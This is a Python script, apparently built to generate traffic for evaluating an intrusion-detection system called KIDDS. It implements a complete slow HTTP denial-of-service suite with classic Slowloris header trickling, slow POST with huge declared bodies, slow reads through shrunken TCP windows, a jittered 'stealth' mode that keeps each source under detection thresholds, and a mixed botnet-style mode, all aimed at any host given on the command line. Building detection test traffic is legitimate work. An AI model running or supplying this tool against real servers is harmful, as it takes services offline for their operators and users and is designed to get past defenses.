#!/usr/bin/env python3
"""
Advanced Slowloris & Slow HTTP Attack Suite for KIDDS Evaluation

Supported Attack Vectors:
  1. 'headers' (Classic Slowloris):
     Sends incomplete HTTP request headers (GET /?rand HTTP/1.1), followed by
     trickle headers ('X-a: rand\\r\\n') every T seconds. Never sends the closing '\\r\\n\\r\\n'.

  2. 'body' / 'rudy' (R-U-Dead-Yet / Slow POST):
     Sends complete headers with a huge Content-Length (e.g. 1,000,000 bytes) and
     POST method, then trickles the body data 1 byte every T seconds.

  3. 'read' (Slow Read Attack):
     Requests large static files (e.g. /large.bin) with minimal TCP window size or
     throttled receive buffer, reading only a few bytes at long intervals.

  4. 'stealth' (Distributed Sub-Threshold Slowloris):
     Distributes slow connections with intentional inter-arrival jitter, keeping
     concurrency per worker/source IP below typical thresholds (e.g., <= 15 conns).

  5. 'mixed':
     Simulates a polymorphic botnet combining slow headers, slow body, and slow read.

Usage:
  python3 slowloris_suite.py <target_host> --port 80 --mode [headers|body|read|stealth|mixed] --sockets 300 --duration 30
"""

import argparse
import logging
import random
import socket
import ssl
import sys
import threading
import time

USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0"
]


class SlowAttackWorker:
    def __init__(self, host, port, mode, interval, use_ssl=False,
                 chunk_min=1, chunk_max=32, win_min=256, win_max=2048,
                 burst_stall=False, chunked=False, silent=False):
        self.host = host
        self.port = port
        self.mode = mode
        self.interval = interval
        self.use_ssl = use_ssl
        self.chunk_min = max(1, chunk_min)
        self.chunk_max = max(self.chunk_min, chunk_max)
        self.win_min = max(64, win_min)
        self.win_max = max(self.win_min, win_max)
        self.burst_stall = burst_stall
        self.chunked = chunked
        self.silent = silent
        self.tick = 0
        self.sock = None
        self.running = True

    def create_socket(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)

        if self.mode == "read":
            # Set variable TCP receive buffer to throttle server-side TCP window
            try:
                rcv = random.randint(self.win_min, self.win_max)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, rcv)
            except Exception:
                pass

        if self.use_ssl:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=self.host)

        s.connect((self.host, self.port))
        ua = random.choice(USER_AGENTS)

        if self.mode in ("headers", "stealth"):
            # Incomplete GET headers
            req = (
                f"GET /?{random.randint(1000, 999999)} HTTP/1.1\r\n"
                f"Host: {self.host}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Accept-Language: en-US,en;q=0.5\r\n"
            )
            s.sendall(req.encode("utf-8"))

        elif self.mode == "body":
            # Slow POST with large declared body or Transfer-Encoding: chunked
            if self.chunked:
                req = (
                    f"POST /?{random.randint(1000, 999999)} HTTP/1.1\r\n"
                    f"Host: {self.host}\r\n"
                    f"User-Agent: {ua}\r\n"
                    f"Content-Type: application/x-www-form-urlencoded\r\n"
                    f"Transfer-Encoding: chunked\r\n"
                    f"Connection: keep-alive\r\n\r\n"
                )
            else:
                content_len = random.randint(50000, 10000000)
                req = (
                    f"POST /?{random.randint(1000, 999999)} HTTP/1.1\r\n"
                    f"Host: {self.host}\r\n"
                    f"User-Agent: {ua}\r\n"
                    f"Content-Type: application/x-www-form-urlencoded\r\n"
                    f"Content-Length: {content_len}\r\n"
                    f"Connection: keep-alive\r\n\r\n"
                )
            s.sendall(req.encode("utf-8"))
            if self.burst_stall:
                burst_sz = random.randint(512, 1400)
                data = "b" * burst_sz
                if self.chunked:
                    data = f"{burst_sz:x}\r\n{data}\r\n"
                s.sendall(data.encode("utf-8"))

        elif self.mode == "read":
            # Slow read of server content
            req = (
                f"GET /large.bin?{random.randint(1000, 999999)} HTTP/1.1\r\n"
                f"Host: {self.host}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Connection: keep-alive\r\n\r\n"
            )
            s.sendall(req.encode("utf-8"))

        return s

    def run(self):
        while self.running:
            try:
                if not self.sock:
                    self.sock = self.create_socket()

                # Trickle keep-alive payload depending on mode with variable chunk size
                self.tick += 1
                sz = random.randint(self.chunk_min, self.chunk_max)
                if self.mode in ("headers", "stealth"):
                    if not self.silent:
                        pad = "x" * max(1, sz - 6)
                        hdr = f"X-a: {pad}\r\n"
                        self.sock.sendall(hdr.encode("utf-8"))

                elif self.mode == "body":
                    # Send variable-size chunk of POST body (or chunked frame)
                    payload = "a" * sz
                    if self.chunked:
                        payload = f"{sz:x}\r\n{payload}\r\n"
                    self.sock.sendall(payload.encode("utf-8"))

                elif self.mode == "read":
                    # Slowly drain small variable amount of bytes from server
                    try:
                        self.sock.settimeout(2)
                        data = self.sock.recv(sz)
                        if not data:
                            self.sock.close()
                            self.sock = None
                    except socket.timeout:
                        pass

                # Sleep interval with proportional jitter (supports sub-second IAT)
                sleep_t = max(self.interval * random.uniform(0.5, 1.5), 0.01)
                time.sleep(sleep_t)

            except Exception:
                if self.sock:
                    try:
                        self.sock.close()
                    except Exception:
                        pass
                    self.sock = None
                time.sleep(1)

    def stop(self):
        self.running = False
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass


def main():
    parser = argparse.ArgumentParser(description="KIDDS Advanced Slowloris & Slow HTTP Attack Suite")
    parser.add_argument("host", help="Target server IP or hostname")
    parser.add_argument("-p", "--port", type=int, default=80, help="Target port (default 80)")
    parser.add_argument("-m", "--mode", choices=["headers", "body", "read", "stealth", "mixed"],
                        default="headers", help="Attack vector variant")
    parser.add_argument("-s", "--sockets", type=int, default=150, help="Total active attack sockets")
    parser.add_argument("-i", "--interval", type=float, default=5.0, help="Keep-alive trickle interval in seconds")
    parser.add_argument("-d", "--duration", type=int, default=30, help="Attack duration in seconds (0 = infinite)")
    parser.add_argument("--ssl", action="store_true", help="Enable HTTPS/TLS")
    parser.add_argument("--chunk-min", type=int, default=1, help="Min trickle/read chunk size in bytes")
    parser.add_argument("--chunk-max", type=int, default=64, help="Max trickle/read chunk size in bytes")
    parser.add_argument("--win-min", type=int, default=256, help="Min SO_RCVBUF window for read mode")
    parser.add_argument("--win-max", type=int, default=2048, help="Max SO_RCVBUF window for read mode")
    parser.add_argument("--burst-stall", action="store_true", help="Send 1 large burst before stalling (body mode)")
    parser.add_argument("--chunked", action="store_true", help="Use Transfer-Encoding: chunked (body mode)")
    parser.add_argument("--silent", action="store_true", help="Send partial headers and stay silent (headers mode)")
    args = parser.parse_args()

    logging.basicConfig(level=logging.INFO, format="[%(asctime)s] %(message)s")
    logging.info(f"Starting Slow HTTP Attack against {args.host}:{args.port}")
    logging.info(
        f"Mode: {args.mode.upper()} | Sockets: {args.sockets} | Interval: {args.interval}s | "
        f"Chunk: {args.chunk_min}..{args.chunk_max}B | Win: {args.win_min}..{args.win_max}B"
    )

    workers = []
    modes_pool = ["headers", "body", "read"] if args.mode == "mixed" else [args.mode]

    for i in range(args.sockets):
        chosen_mode = random.choice(modes_pool)
        w = SlowAttackWorker(
            args.host, args.port, chosen_mode, args.interval, args.ssl,
            args.chunk_min, args.chunk_max, args.win_min, args.win_max,
            args.burst_stall, args.chunked, args.silent,
        )
        workers.append(w)
        t = threading.Thread(target=w.run, daemon=True)
        t.start()
        # Stagger connection ramp-up to avoid immediate SYN drop
        if i % 25 == 0:
            time.sleep(0.1)

    logging.info(f"All {args.sockets} attack threads initialized and active.")

    try:
        t_start = time.time()
        while True:
            time.sleep(1)
            elapsed = time.time() - t_start
            active = sum(1 for w in workers if w.sock is not None)
            if int(elapsed) % 5 == 0:
                logging.info(f"[{elapsed:.0f}s] Active Slow Sockets: {active}/{args.sockets}")
            if args.duration > 0 and elapsed >= args.duration:
                break
    except KeyboardInterrupt:
        logging.info("Attack interrupted by user.")
    finally:
        logging.info("Stopping attack workers...")
        for w in workers:
            w.stop()
        logging.info("Attack stopped successfully.")


if __name__ == "__main__":
    main()
